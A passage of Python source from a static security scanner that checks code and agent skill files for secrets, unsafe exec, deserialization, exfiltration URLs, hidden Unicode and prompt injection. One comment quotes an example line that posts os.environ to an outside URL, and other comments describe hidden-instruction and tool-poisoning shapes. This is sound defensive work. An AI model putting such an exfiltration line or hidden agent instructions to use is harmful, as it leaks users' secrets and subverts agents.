    has_cli_import = file_lang == "python" and _found(_CLI_IMPORT_RE)
    # The two JS helpers below are read only when a JS exec call is classified, so
    # they are computed on first use (each is a pure function of the file).
    js_lazy: dict[str, object] = {}

    def _js_cli() -> object:
        if "cli" not in js_lazy:
            js_lazy["cli"] = (_js_cli_expr_checker(content, lines)
                              if file_lang in ("javascript", "typescript") else None)
        return js_lazy["cli"]

    # Precision PR 2: a bare JS `exec(` / `spawn(` / `fork(` is child_process only when
    # the file references the module at all — otherwise it is a local function (a
    # wrapAnsi helper, a `$exec` RegExp binding, an `exec` callback parameter).
    js_has_child_process = file_lang != "python" and "child_process" in content

    def _js_local_cp_names() -> object:
        if "local" not in js_lazy:
            js_lazy["local"] = (
                {n for n in _JS_AMBIGUOUS_CP if _js_defines_locally(content, n)}
                if file_lang != "python" and not js_has_child_process else set()
            )
        return js_lazy["local"]

    # A TypeScript declaration file is types only: no code runs from it.
    is_declaration = file_path.lower().endswith((".d.ts", ".d.mts", ".d.cts"))
    # Lines swallowed by a multi-line exec call already classified at its first line —
    # the per-line `shell=True` rule must not double-report inside that call.
    consumed_until = -1
    suppressed_lines: set[int] = set()

    # Inline Rust unit tests (`#[cfg(test)] mod tests { … }`) compile only for
    # `cargo test`: lines inside them are graded like a file under tests/.
    test_lines: set[int] = set()
    if file_lang == "rust" and not file_test_or_doc:
        from src.scanner.rust_tests import rust_test_lines
        test_lines = rust_test_lines(content)

    # Per-line rule lists: each group's rules, minus those whose regex cannot match the
    # line (it lacks every literal the regex requires; see src/scanner/prefilter.py),
    # and, in the groups whose loop drops a language-tagged rule right after its search
    # matches, minus the rules for other languages. Each loop below skips a rule whose
    # search finds nothing, so trying only these rules gives the same findings.
    def _other_lang(rule: tuple) -> bool:
        return not _lang_ok(rule[0], file_lang)

    # Calls through a name the file binds to an exec function (`const { execSync: run }
    # = require('child_process')`, `from subprocess import run as r`, `sh = os.system`):
    # classified as the function they stand for (src/scanner/exec_alias.py).
    alias_tab = (exec_alias.py_aliases(content) if file_lang == "python"
                 else exec_alias.js_aliases(content) if file_lang in ("javascript",
                                                                     "typescript")
                 else exec_alias.Aliases(""))
    js_alias_re = exec_alias.js_call_re(alias_tab) if alias_tab.lang == "js" else None
    py_alias_res = ({"subprocess.run / Popen (Python)": exec_alias.py_call_re(
                         alias_tab, "subprocess"),
                     "os.system / os.popen (Python)": exec_alias.py_call_re(alias_tab, "os")}
                    if alias_tab.lang == "python" and alias_tab else {})
    # The same alias calls, for "is this npx string run?" (`_npx_string_runs`).
    alias_run_res = tuple(r for r in (js_alias_re, *py_alias_res.values()) if r is not None)
    # Extra regexes per rule: the rule also fires on these (line set = the union).
    extra_exec: dict[str, list[re.Pattern[str]]] = {}
    if js_cp_call_re is not None:
        # "execSync / spawn (Node.js)" also fires on a call through a child_process
        # alias; its line set is the union of both regexes' lines.
        extra_exec.setdefault("execSync / spawn (Node.js)", []).append(js_cp_call_re)
    if js_alias_re is not None:
        extra_exec.setdefault("execSync / spawn (Node.js)", []).append(js_alias_re)
    for rule_name, rx in py_alias_res.items():
        if rx is not None:
            extra_exec.setdefault(rule_name, []).append(rx)
    exec_rules = [
        (n, AnyOf(p, *extra_exec[n]), s) if n in extra_exec else (n, p, s)
        for n, p, s in UNSAFE_EXEC_PATTERNS]
    plans = [
        lf.plan(SECRET_PATTERNS),
        lf.plan(exec_rules, _other_lang),
        lf.plan(INSECURE_DESERIALIZATION_PATTERNS, _other_lang),
        lf.plan(FS_ACCESS_PATTERNS, _other_lang),
        lf.plan(EXFILTRATION_PATTERNS),
        lf.plan(DYNAMIC_REMOTE_LOAD_PATTERNS, _other_lang),
        lf.plan(INVISIBLE_UNICODE_PATTERNS),
        lf.plan(PROMPT_INJECTION_PATTERNS + (
            METADATA_INJECTION_PATTERNS if (is_metadata or metadata_text) else [])),
        lf.plan(OBFUSCATION_PATTERNS),
    ]
    # Lines that run a PowerShell download saved on an earlier line: the pipe rule
    # applies there too (read joined to the assignment in the loop below).
    ps_joined = pipe_shell.stored_downloads(lines) if "$" in content else {}
    # Fenced code blocks of a Markdown file are read as code by the pipe rule.
    pipe_prose = Path(file_path).suffix.lower() in pipe_shell.PROSE_EXTS
    pipe_fenced = pipe_shell.fenced_lines(lines) if pipe_prose else set()
    # ...and lines that run a file a PowerShell request downloaded (`iwr X -OutFile f;
    # Start-Process f`): an unchecked script is read as the pipe it amounts to, beside
    # the line's own text; a program (.exe / .msi …), or a script checked by hash or
    # signature first, is a finding of its own, graded the same in every file type.
    dl_pipes, dl_programs = pipe_shell.download_runs(lines, pipe_prose, pipe_fenced,
                                                     file_path)
    for i, as_pipe in dl_pipes.items():
        ps_joined[i] = f"{as_pipe}\n{ps_joined.get(i, lines[i])}"
    for i, sev in dl_programs:
        if _is_allowlisted(file_path, pipe_shell.DOWNLOADED_PROGRAM_RUN, allowlist):
            continue
        g_sev, _payload = _graded("defect", sev, False)
        findings.append(Finding(
            category="dynamic_remote_load", name=pipe_shell.DOWNLOADED_PROGRAM_RUN,
            severity=g_sev, file_path=file_path, line_number=i + 1,
            snippet=lines[i].strip()[:120], remediation=pipe_shell.WHY_PROGRAM_RUN))
    if ps_joined:
        pipe_rule = next(r for r in DYNAMIC_REMOTE_LOAD_PATTERNS
                         if r[0] == pipe_shell.PIPE_TO_SHELL)
        rtab = plans[5].table
        for i in ps_joined:
            here = tuple(rtab.get(i, plans[5].default))
            rtab[i] = here if pipe_rule in here else here + (pipe_rule,)
    (secret_plan, exec_plan, deser_plan, fs_plan, exfil_plan, remote_plan, unicode_plan,
     injection_plan, obfuscation_plan) = ((p.table.get, p.default) for p in plans)
    # Text an agent reads as prose (SKILL.md, AGENTS.md, a served tool description):
    # `#` / `*` lines there are headings and bullets, not comments.
    markdown_like = (is_metadata or metadata_text
                     or Path(file_path).suffix.lower() in (".md", ".mdx", ".markdown"))
    non_rgi_memo: list[int] = []

    def _file_non_rgi() -> int:
        """Non-RGI subdivision flags in the whole file (counted once, lazily)."""
        if not non_rgi_memo:
            non_rgi_memo.append(non_rgi_flag_count(content))
        return non_rgi_memo[0]

    def _check_unicode(line: str, idx: int, stripped: str, *, in_comment: bool) -> None:
        """Invisible / smuggled Unicode on one line (one finding per line)."""
        for name, pattern, severity in unicode_plan[0](idx, unicode_plan[1]):
            if in_comment and name.startswith("Zero-width"):
                # A stray ZWSP pasted into a comment (`≥ 3.12.<ZWSP>`) changes no code
                # and hides nothing; a RUN of zero-width characters is the hidden-text
                # (steganography) shape, the same bar as shipped markdown.
                if ZERO_WIDTH_RUN_RE.search(line) and not _is_allowlisted(
                        file_path, ZERO_WIDTH_RUN_NAME, allowlist):
                    findings.append(Finding(
                        category="hidden_unicode", name=ZERO_WIDTH_RUN_NAME, severity="medium",
                        file_path=file_path, line_number=idx + 1, snippet=stripped[:120]))
                    break
                continue
            if pattern.search(line) and not _benign_unicode_only(
                    name, pattern, line, _file_non_rgi()):
                if _is_allowlisted(file_path, name, allowlist):
                    continue
                effective_severity = severity
                if name.startswith("Bidirectional") and _bidi_cannot_reorder_code(
                        line, in_comment or idx in _string_state()[0], file_lang):
                    # Trojan Source deceives a human reading CODE: the reordering is per
                    # line. A line wholly inside a docstring / template / comment has no
                    # code to reorder (bandit documents the attack in one); a minified
                    # bundle line is not read by a reviewer (precision PR 2). A comment
                    # line that opens or closes a block comment keeps its severity: the
                    # "commenting-out" variant (`/*<RLO> } <LRI>if (admin)<PDI> */`).
                    effective_severity = "low"
                remediation = ""
                if (name.startswith("Bidirectional") and effective_severity == "high"
                        and not in_comment and test_fixture_file
                        and idx not in _string_state()[0]
                        and _bidi_confined_to_literals(line, file_lang)):
                    # Test data (a path-sanitizer test's unprintable segment): the
                    # control is closed inside its string, so no code outside the
                    # literal is reordered. Reported low, with the clean fix.
                    effective_severity = "low"
                    remediation = BIDI_TEST_DATA_WHY
                if is_skill_md:
                    # A SKILL.md is what the agent loads as its instructions: hidden
                    # Unicode there is at least high, and a zero-width run or Tags-block
                    # text (an instruction the reader cannot see) is critical.
                    effective_severity = _skill_md_unicode_severity(
                        name, line, effective_severity)
                findings.append(Finding(
                    category="hidden_unicode",
                    name=name,
                    severity=effective_severity,
                    file_path=file_path,
                    line_number=idx + 1,
                    snippet=stripped[:120],
                    remediation=remediation,
                ))
                break

    declares_tools_memo: list[bool] = []

    def _declares_tools() -> bool:
        if not declares_tools_memo:
            declares_tools_memo.append(_found(SSRF_TOOL_SURFACE_RE))
        return declares_tools_memo[0]

    def _check_injection(line: str, idx: int, stripped: str) -> None:
        """Prompt injection / tool poisoning on one line (one finding per line)."""
        if idx >= skill_body_from:
            return  # a SKILL.md body line: graded by skill_prose (above)
        # Check prompt injection / tool-description poisoning (metadata files also get the
        # wider tool-poisoning shapes that would be noisy on code lines).
        for name, pattern, severity in injection_plan[0](idx, injection_plan[1]):
            if pattern.search(line):
                if _is_allowlisted(file_path, name, allowlist):
                    continue
                # Downgrade in test/doc/infra files — EXCEPT manifest/skill metadata,
                # which is the actual attack surface (a poisoned description is not a doc).
                effective_severity = severity
                if is_downgraded and not is_metadata and severity in ("critical", "high"):
                    effective_severity = "medium"
                # Precision PR 2: a bare `<instructions>` / `</system>` tag in a library's
                # OWN prompt template (langchain's summarization prompt) structures text
                # it sends to its own model call. It is a high only where an agent reads
                # it as a tool definition: metadata files and files that declare tools.
                if (name == "Injected system/role directive" and effective_severity == "high"
                        and not (is_metadata or metadata_text)
                        and all(_INJECTION_TAG_ONLY_RE.fullmatch(mm.group(0))
                                for mm in pattern.finditer(line))):
                    if not _declares_tools():
                        effective_severity = "medium"
                # A "System prompt:" LABEL whose only content is a format placeholder
                # (`"failed to prepend system prompt: %s"`, `f"System prompt:\n{sp}"`)
                # carries no instruction itself: medium, never blocking.
                if (name == "Injected system/role directive" and effective_severity == "high"
                        and not (is_metadata or metadata_text)
                        and _system_prompt_label_only(line, pattern)):
                    effective_severity = "medium"
                findings.append(Finding(
                    category="prompt_injection",
                    name=name,
                    severity=effective_severity,
                    file_path=file_path,
                    line_number=idx + 1,
                    snippet=stripped[:120],
                ))
                return

    # A line no rule can match does nothing in the loop below unless it carries the
    # suppression marker (counted even when nothing matches), so only these lines run.
    if any(p.always_active for p in plans):
        scan_idxs: list[int] | range = range(len(lines))
    else:
        scan_idxs = sorted(set().union(
            *(p.table for p in plans), lf.lines_containing(_SUPPRESSION_COMMENT)))

    for idx in scan_idxs:
        line = lines[idx]
        line_num = idx + 1
        secret_rules = secret_plan[0](idx, secret_plan[1])
        exec_rules_here = exec_plan[0](idx, exec_plan[1])
        deser_rules = deser_plan[0](idx, deser_plan[1])
        fs_rules = fs_plan[0](idx, fs_plan[1])
        exfil_rules = exfil_plan[0](idx, exfil_plan[1])
        remote_rules = remote_plan[0](idx, remote_plan[1])
        obfuscation_rules = obfuscation_plan[0](idx, obfuscation_plan[1])
        if test_lines:
            in_test = idx in test_lines
            is_test_or_doc = file_test_or_doc or in_test
            is_downgraded = file_downgraded or in_test
        # Comment lines (basic heuristic) skip every rule group but hidden Unicode: an
        # invisible / bidi character in a comment is still Trojan Source and still
        # smuggles text past a reviewer to whoever (or whatever agent) reads the file.
        # Prompt-injection rules stay off in code comments (no agent reads a comment as
        # an instruction to it; a security library documents the phrases there). In
        # markdown-like agent text (SKILL.md / AGENTS.md / a tool description) `#` and
        # `*` open headings and bullets, which ARE the text an agent reads: no skip.
        # Code rule groups stay off on those lines, except pipe-to-shell in markdown-like
        # text: a heading or bullet there is an instruction the agent runs, so that one
        # rule reads the line through the normal path (its exemptions apply) and every
        # other group stays off.
        stripped = line.strip()
        md_line_done = False
        if stripped.startswith(("#", "//", "*", "/*")):
            _check_unicode(line, idx, stripped, in_comment=not markdown_like)
            if markdown_like:
                _check_injection(line, idx, stripped)
            pipe_rules = tuple(
                rule for rule in remote_rules
                if rule[0] == pipe_shell.PIPE_TO_SHELL and rule[1].search(line)
            ) if markdown_like else ()
            if not pipe_rules:
                continue
            secret_rules = exec_rules_here = deser_rules = fs_rules = ()
            exfil_rules = obfuscation_rules = ()
            remote_rules = pipe_rules
            md_line_done = True
        # Only the code groups read is_prose, and a line none of their regexes matches
        # gives no finding either way: those lines skip the groups (and the
        # string-state pass is never needed for them).
        code_rules = (exec_rules_here, deser_rules, fs_rules, exfil_rules, remote_rules,
                      obfuscation_rules)
        if any(code_rules) and idx not in ps_joined and not any(
                rule[1].search(line) for group in code_rules for rule in group):
            exec_rules_here = deser_rules = fs_rules = ()
            exfil_rules = remote_rules = obfuscation_rules = ()
            is_prose = False
        else:
            is_prose = any(code_rules) and (idx in _string_state()[0] or is_declaration)
        # NOTE: (#6) we deliberately do NOT skip an entire line just because it contains
        # the word "example"/"placeholder" — that let an attacker neutralize any rule with
        # `# example` and silently ignored real code like
        # `requests.post("https://example.com/collect", data=os.environ)`. Placeholder
        # handling is now scoped to the matched secret VALUE only (see the secret loop).

        # --- Option 1: Inline suppression ---
        # If the line contains "ag-scan:ignore", it suppresses LOW/MEDIUM findings
        # (legitimate false-positive silencing) — but it can NOT hide a critical/high:
        # a suppression comment on a line that matches a critical/high pattern falls
        # through to normal processing (which still applies allowlist/context/lang and
        # then emits the finding), so hiding a real critical with a one-line comment is
        # no longer free. Every suppression still counts toward the suppression penalty.
        if _SUPPRESSION_COMMENT in line:
            suppressed_count += 1
            suppressed_lines.add(line_num)
            if not _line_has_blocking_match(line, file_lang):
                continue
            # else: fall through — the critical/high finding is created below.

        # Check secrets
        for name, pattern, severity in secret_rules:
            # The first match on the line whose VALUE is not a placeholder: a filler
            # token earlier on a (minified) line must not hide a real one after it.
            match = None
            for cand in pattern.finditer(line):
                # Skip if the MATCHED VALUE is clearly a placeholder (not the whole
                # line). The captured value (group 1 when present, else the match).
                val = cand.group(1) if cand.groups() else cand.group()
                # Collapse separators/case so "CHANGE-ME-IN-PRODUCTION", "change_me",
                # "your-api-key" all reduce to a comparable core before matching.
                val_norm = re.sub(r"[^a-z0-9]", "", val.lower())
                if (any(tok in val_norm for tok in _SECRET_PLACEHOLDER_CORES)
                        or _is_counting_placeholder(val)
                        or _is_filler_placeholder(val)
                        or _is_fake_fixture_secret(val_norm, file_path)):
                    continue
                match = cand
                break
            if match:
                # --- Option 2: Allowlist check ---
                if _is_allowlisted(file_path, name, allowlist):
                    continue
                # A DISTINCTIVE provider secret (AWS/GitHub/private key/…) in a test/doc
                # file is a real leak — surface it, downgraded, instead of hiding it
                # (dropping test/doc secrets entirely made a genuine leaked key invisible).
                # A GENERIC "api_key = <random>" in a tutorial is almost always an example,
                # so it stays skipped there to avoid noise. Placeholder + allowlist filters
                # (above) already removed the obvious fakes.
                sev = severity
                secret_payload = False
                if is_test_or_doc:
                    if name.startswith("Generic"):
                        continue
                    if payload_mode and name in _PAYLOAD_SECRET_NAMES:
                        secret_payload = True
                    else:
                        sev = "medium" if severity in ("critical", "high") else "low"
                # Precision pass #4: a generic key must LOOK like a credential (entropy,
                # letters+digits, no path separator) — `TOKEN = "auth-request-type/at"`
                # is a protocol constant, not a secret.
                if name == "Generic API Key assignment" and not _generic_secret_plausible(val):
                    continue
                # Precision PR 2: a key the NAME says is a shipped default / public /
                # demo value (ethers' `defaultApiKey` for its community endpoints) is
                # published on purpose: reported, medium, not a leaked credential.
                if (name == "Generic API Key assignment" and sev == "high"
                        and _SHARED_KEY_NAME_RE.search(
                            _assigned_identifier(line, match.start()))):
                    sev = "medium"
                # A value introduced as an example inside help text ("…access logs.
                # Example api_key='d5345c…'" in a FastAPI Query description) is
                # documentation: reported, medium, never blocking.
                if (name == "Generic API Key assignment" and sev == "high"
                        and _is_documented_example(line, match.start())
                        and not _LIVE_KEY_PREFIX_RE.match(val)):
                    sev = "medium"
                # A PEM EC key whose private scalar is trivially small (a
                # deliberately compromised d=4 CA key) protects nothing: reported, low.
                if (name == "Private Key block" and _pem_trivial_ec_key(lines, idx)
                        and not _KEY_USED_LIVE_RE.search(content)):
                    trivial = Finding(
                        category="secret",
                        name="Private Key block (trivial placeholder EC key)",
                        severity="low",
                        file_path=file_path,
                        line_number=line_num,
                        snippet=_redact_secret(stripped[:120], match),
                        remediation=WHY_TRIVIAL_KEY,
                    )
                    # What it would have been: restored when other code in view loads
                    # this key (its holder or its file) and calls a live service
                    # (`restore_rule_examples`).
                    trivial.trivial_key_pre = (  # type: ignore[attr-defined]
                        sev, secret_payload, name, _pem_holder_name(lines, idx))
                    findings.append(trivial)
                    break
                # Precision pass #3: a PEM HEADER with no key body is key-HANDLING code
                # (marker tuples, startswith(), regexes) — reported as a capability.
                if name == "Private Key block" and not _pem_has_body(lines, idx, match.end()):
                    findings.append(Finding(
                        category="secret",
                        name="Private Key block marker (no key body)",
                        severity="info",
                        file_path=file_path,
                        line_number=line_num,
                        snippet=stripped[:120],
                        kind="capability",
                        capability="secret:pem_handling",
                    ))
                    break
                findings.append(Finding(
                    category="secret",
                    name=name,
                    severity=sev,
                    file_path=file_path,
                    line_number=line_num,
                    snippet=_redact_secret(stripped[:120], match),
                    payload=secret_payload,
                ))
                break  # one finding per line for secrets

        # Check unsafe exec (code group — skipped in docstrings; and a `def eval(` is a
        # definition, not the builtin).
        if exec_rules_here and not is_prose and not _DEF_EVAL_EXEC_RE.search(stripped):
            for name, pattern, severity in exec_rules_here:
                pattern = getattr(pattern, "first", pattern)
                if not pattern.search(line) and not any(
                        rx.search(line) for rx in extra_exec.get(name, ())):
                    continue
                # Language dispatch (#2): skip a language-specific pattern on a
                # non-matching file (e.g. Python exec() on a .mjs file).
                if not _lang_ok(name, file_lang):
                    continue
                # --- Option 2: Allowlist check ---
                if _is_allowlisted(file_path, name, allowlist):
                    continue
                # --- Option 3: Context-aware check (eval/exec exemptions) ---
                if _is_safe_exec_context(line, name, file_path, content):
                    continue
                # Inside a multi-line call already classified above (its `shell=True`
                # line, say): never double-report.
                if idx <= consumed_until and name == "shell=True (Python)":
                    continue
                effective_severity = severity
                kind = "defect"
                capability = ""
                label = ""
                verdict = None
                payload = False
                if name == "child_process (Node.js)":
                    # Importing child_process is a capability; the calls are what count.
                    # One finding per line: when this line also CALLS through the module
                    # (`require('child_process').exec(...)`), let the call rule classify it.
                    if js_cp_call_re is not None and js_cp_call_re.search(line):
                        continue
                    verdict = ("capability", "info", "imports child_process", "process:spawn")
                elif name == "shell=True (Python)":
                    # A `shell=True` the call classifier did not read (a wrapper such as
                    # `trio.lowlevel.open_process`, a bare `Popen`): a shell IS invoked,
                    # so it stays a defect — critical only next to untrusted input, the
                    # same rule the classifier applies. Text inside a string literal
                    # (an error message) is not a keyword argument.
                    sm = pattern.search(line)
                    if sm and _in_py_string_literal(line, sm.start()):
                        continue
                    # `def runcmd(cmd, shell=True):` is a parameter default, not a call;
                    # the call inside the function is classified on its own line.
                    if re.match(r"\s*(?:async\s+)?def\s", line):
                        continue
                    stmt = "\n".join(lines[max(0, idx - 6): idx + 1])
                    near = _near(untrusted, idx, _UNTRUSTED_WINDOW)
                    if near and _untrusted_flows(lines, idx, stmt, untrusted):
                        verdict = ("defect", "critical",
                                   "shell=True on untrusted input", "")
                        payload = True
                    elif near or _decoded_flows(lines, idx, stmt):
                        verdict = ("defect", "high", "shell=True runs a shell command next "
                                   "to untrusted input or a decoded value", "")
                        # A decoded value reaching the shell is the payload; untrusted
                        # input merely nearby is not.
                        payload = not near or _decoded_flows(lines, idx, stmt)
                    else:
                        # Precision PR 2 ladder: a wrapper's shell=True with nothing
                        # untrusted in reach is a medium.
                        verdict = ("defect", "medium", "shell=True runs a shell command (no "
                                   "untrusted input in reach)", "")
                elif name in ("subprocess.run / Popen (Python)", "os.system / os.popen (Python)"):
                    m = _PY_EXEC_CALL_RE.search(line)
                    alias_func = None
                    arx = py_alias_res.get(name)
                    if m is None and arx is not None:
                        # A call through an alias (`r(cmd, shell=True)`, `o.system(x)`):
                        # the first one on the line that is code, not string text.
                        # (`def run(self):` defines a method; it calls nothing.)
                        am = next((a for a in arx.finditer(line)
                                   if not _in_py_string_literal(line, a.start())
                                   and not re.search(r"\bdef\s+$", line[:a.start()])),
                                  None)
                        if am is None:
                            continue
                        m, alias_func = am, exec_alias.py_func_of(alias_tab, am)
                    if m:
                        v = _classify_exec_match(lines, idx, m, file_lang, untrusted,
                                                 has_cli_import, func=alias_func)
                        verdict = (v.kind, v.severity, v.label, v.capability)
                        payload = v.payload
                        consumed_until = max(consumed_until, idx + v.consumed_lines - 1)
                elif name == "execSync / spawn (Node.js)":
                    cands = list(_JS_EXEC_CALL_RE.finditer(line)) + (
                        list(js_cp_call_re.finditer(line)) if js_cp_call_re is not None else []
                    ) + (list(js_alias_re.finditer(line)) if js_alias_re is not None else [])
                    tpl_in = "`" if idx in _string_state()[1] else None
                    code_hits = [c for c in cands
                                 if not _js_call_is_text_or_def(line, c.start(), tpl_in)]
                    if cands and not code_hits:
                        # Only inside a string / comment (`'Use the RegExp#exec() method'`,
                        # `} // execSync()`) or a definition (`function execSync(cmd) {`).
                        continue
                    m = min(code_hits, key=lambda c: c.start()) if code_hits else None
                    if (m and m.group(1) in _js_local_cp_names()
                            and m.group(0).startswith(m.group(1))):
                        continue  # a local exec()/spawn()/fork(), not child_process
                    if m:
                        alias = (alias_tab.funcs.get(m.group(1))
                                 if m.group(0).startswith(m.group(1)) else None)
                        v = _classify_exec_match(lines, idx, m, file_lang, untrusted,
                                                 js_cli=_js_cli(),
                                                 func=alias[1] if alias else None)
                        verdict = (v.kind, v.severity, v.label, v.capability)
                        payload = v.payload
                        consumed_until = max(consumed_until, idx + v.consumed_lines - 1)
                elif name in ("eval() call (Python)", "exec() call (Python)"):
                    m = _PY_EVAL_CALL_RE.search(line)
                    if m:
                        v = _classify_eval_match(lines, idx, m, untrusted)
                        if v is None:
                            break  # reported by the obfuscation rule on this line
                        verdict = (v.kind, v.severity, v.label, v.capability)
                        payload = v.payload
                if verdict is not None:
                    kind, effective_severity, label, capability = verdict
                # Downgrade severity in test/doc/infra files (defects only)
                effective_severity, payload = _graded(kind, effective_severity, payload)
                findings.append(Finding(
                    category="unsafe_exec",
                    name=name,
                    severity=effective_severity,
                    file_path=file_path,
                    line_number=line_num,
                    snippet=stripped[:120],
                    remediation=_why(label, "unsafe_exec", kind),
                    kind=kind,
                    capability=capability,
                    payload=payload,
                ))
                break

        # Check insecure deserialization (#7) — RCE class; NOT discounted for MCP.
        # pickle/marshal/dill of a LOCAL source (own cache, caller-chosen protocol) is a
        # capability; next to untrusted input it stays the original high. yaml.load /
        # allow_pickle / torch.load are unchanged.
        if not is_prose:
            for name, pattern, severity in deser_rules:
                if not pattern.search(line):
                    continue
                if not _lang_ok(name, file_lang):
                    continue
                if _is_allowlisted(file_path, name, allowlist):
                    continue
                effective_severity = severity
                kind = "defect"
                capability = ""
                label = ""
                if name.startswith("numpy.load allow_pickle") and not _NP_LOAD_CTX_RE.search(
                        "\n".join(lines[max(0, idx - 3): idx + 1])):
                    # `def save(file, arr, allow_pickle=True)`: a parameter default or a
                    # SAVE call writes a pickle; only a load call reads one (PR 2).
                    continue
                if name.startswith("yaml.load") and _ruamel_safe_receiver(content, line):
                    # ruamel.yaml's `YAML()` loads round-trip (safe) unless typ='unsafe'.
                    continue
                if name.startswith("yaml.load") and _ruamel_factory_line(content, line):
                    # A safe ruamel loader built by a factory function (serena): low, and
                    # restored when any file in view makes a ruamel loader unsafe
                    # (`restore_ruamel_factory`, run from restore_shown_scripts).
                    pre_sev, pre_payload = _graded("defect", effective_severity, False)
                    low = Finding(
                        category="insecure_deserialization", name=name, severity="low",
                        file_path=file_path, line_number=line_num, snippet=stripped[:120],
                        remediation=WHY_RUAMEL_FACTORY)
                    low.ruamel_pre = (pre_sev, pre_payload)  # type: ignore[attr-defined]
                    findings.append(low)
                    break
                if name.startswith("yaml.load") and _yaml_receiver_not_pyyaml(content, line):
                    continue  # the project's own `YAML` class, not PyYAML
                if _PY_DESER_CALL_RE.search(line) and not _near(untrusted, idx, _UNTRUSTED_WINDOW):
                    kind, effective_severity, capability = "capability", "low", "data:deserialize"
                    label = "deserializes pickle/marshal data from a local source"
                elif _PY_DESER_CALL_RE.search(line) and not _untrusted_flows(
                        lines, idx, line, untrusted):
                    # Flow, not proximity (precision PR 2): scipy unpickles a file a
                    # `.fetch()` 40 lines away downloaded (in another function). A
                    # medium; high when the fetched value reaches the load.
                    effective_severity = "medium"
                    label = ("deserializes pickle/marshal data in a file that reads untrusted "
                             "input (no flow to the call found)")
                # Untrusted input reaching a pickle/marshal load is the payload shape
                # (the two branches above took every other pickle/marshal call).
                effective_severity, payload = _graded(
                    kind, effective_severity, bool(_PY_DESER_CALL_RE.search(line)))
                findings.append(Finding(
                    category="insecure_deserialization",
                    name=name,
                    severity=effective_severity,
                    file_path=file_path,
                    line_number=line_num,
                    snippet=stripped[:120],
                    remediation=_why(label, "insecure_deserialization", kind),
                    kind=kind,
                    capability=capability,
                    payload=payload,
                ))
                break

        # Check file system access
        if not is_prose:
            for name, pattern, severity in fs_rules:
                if not pattern.search(line):
                    continue
                # Language dispatch (#2)
                if not _lang_ok(name, file_lang):
                    continue
                # --- Option 2: Allowlist check ---
                if _is_allowlisted(file_path, name, allowlist):
                    continue
                # --- Option 3: Context-aware check ---
                if _is_safe_fs_context(line, name, file_path):
                    continue
                effective_severity = severity
                kind = "defect"
                capability = ""
                label = ""
                if name == "rmrf / recursive delete":
                    m = _RMTREE_CALL_RE.search(line)
                    if m and not _rmtree_is_dangerous(lines, idx, m):
                        kind, effective_severity = "capability", "low"
                        capability = "filesystem:delete"
                        label = "deletes a directory tree (non-root path)"
                    else:
                        label = "recursive delete of a root/home path"
                elif name in _FS_RW_RULES and not _near(untrusted, idx, _UNTRUSTED_WINDOW):
                    # Reading / writing a caller- or config-named path is what a file
                    # tool does (paramiko's save_host_keys, pytest's --junitxml). Next
                    # to untrusted input (request body → open(path)) it stays a medium.
                    is_write = "write" in name.lower() or re.search(
                        r"""writeFile|['"][wax]b?\+?['"]""", line) is not None
                    capability = "filesystem:write" if is_write else "filesystem:read"
                    kind, effective_severity = "capability", "low"
                    label = ("writes a file at a runtime path" if is_write
                             else "reads a file at a runtime path")
                # Downgrade severity in test/doc/infra files
                if (kind == "defect" and is_downgraded
                        and effective_severity in ("critical", "high")):
                    effective_severity = "medium"
                # Downgrade for safer pathlib patterns
                if kind == "defect":
                    effective_severity = _downgrade_fs_severity(line, effective_severity)
                findings.append(Finding(
                    category="fs_access",
                    name=name,
                    severity=effective_severity,
                    file_path=file_path,
                    line_number=line_num,
                    snippet=stripped[:120],
                    remediation=_why(label, "fs_access", kind),
                    kind=kind,
                    capability=capability,
                ))
                break

        # Check data exfiltration
        for name, pattern, severity in exfil_rules:
            if is_prose:
                break
            if pattern.search(line):
                if _is_allowlisted(file_path, name, allowlist):
                    continue
                if name == "HTTP POST with sensitive data" and _py_local_fetch_only(
                        line, file_lang):
                    continue
                if (name == "HTTP POST with sensitive data"
                        and _only_fetch_credentials_option(line, pattern)):
                    continue
                # A tunnel host in a host / origin ALLOWLIST (Vite `allowedHosts`,
                # Django `ALLOWED_HOSTS`) is what a server accepts, not where data goes.
                if name == "Outbound webhook/exfil URL":
                    keys = _host_allowlist_entry(lines, idx, pattern)
                    if keys:
                        # Reported low; the caller restores it when another file of
                        # the tree reads the allowlist (settings.ALLOWED_HOSTS[0]).
                        f_low = Finding(
                            category="exfiltration", name=name, severity="low",
                            file_path=file_path, line_number=line_num,
                            snippet=stripped[:120])
                        npm_scripts.mark_allowlist(f_low, severity, keys)
                        findings.append(f_low)
                        continue
                    # A suffix test (`host.endswith(".ngrok.io")`) or a placeholder
                    # tunnel subdomain (`wss://<sub>.ngrok-free.app`) names no
                    # destination. Low, kept visible.
                    if _exfil_host_not_destination(line, pattern):
                        findings.append(Finding(
                            category="exfiltration", name=name, severity="low",
                            file_path=file_path, line_number=line_num,
                            snippet=stripped[:120]))
                        continue
                    # A bare host in a domain-list data file (the Public Suffix List)
                    # is data. Low, kept visible; see _domain_list_entry.
                    if _domain_list_entry(lines, idx):
                        findings.append(Finding(
                            category="exfiltration", name=name, severity="low",
                            file_path=file_path, line_number=line_num,
                            snippet=stripped[:120]))
                        continue
                    # A tunnel ROOT (`"ngrok.io",`) as one element of a Public Suffix
                    # List bundled with code names no tunnel. Low, kept visible; see
                    # _psl_tunnel_root_entry.
                    if file_lang in ("javascript", "typescript") and _psl_tunnel_root_entry(
                            lines, idx, pattern):
                        findings.append(Finding(
                            category="exfiltration", name=name, severity="low",
                            file_path=file_path, line_number=line_num,
                            snippet=stripped[:120]))
                        continue
                    # In JS / TS code only (a JSON / YAML / Python value is read by
                    # code the checks below cannot see): a tunnel host shown as a
                    # placeholder / example, a long domain-list array bundled with
                    # code, or a leading-dot suffix in a host allowlist's (default)
                    # list is data. Low until the tree check finds another file that
                    # reads this file's text (npm_scripts.restore_tunnel_data).
                    if file_lang in ("javascript", "typescript") and (
                            _exfil_host_not_destination(line, pattern, lines, idx)
                            or _bundled_domain_list_entry(lines, idx, pattern)
                            or _suffix_allowlist_default(lines, idx, pattern)):
                        f_low = Finding(
                            category="exfiltration", name=name, severity="low",
                            file_path=file_path, line_number=line_num,
                            snippet=stripped[:120])
                        npm_scripts.mark_tunnel_data(f_low, severity)
                        findings.append(f_low)
                        continue
                    # A host inside a regex / pattern string ARRAY that never reaches
                    # a sink is a signature (a guard's list of what to look for,
                    # 2026-10-26); low until the tree check finds another file that
                    # reads the array or loads this file.
                    from src.scanner.signature_lists import signature_array_entry
                    arrays = signature_array_entry(lines, idx, pattern, file_path)
                    if arrays:
                        f_low = Finding(
                            category="exfiltration", name=name, severity="low",
                            file_path=file_path, line_number=line_num,
                            snippet=stripped[:120])
                        npm_scripts.mark_signature(f_low, severity, arrays)
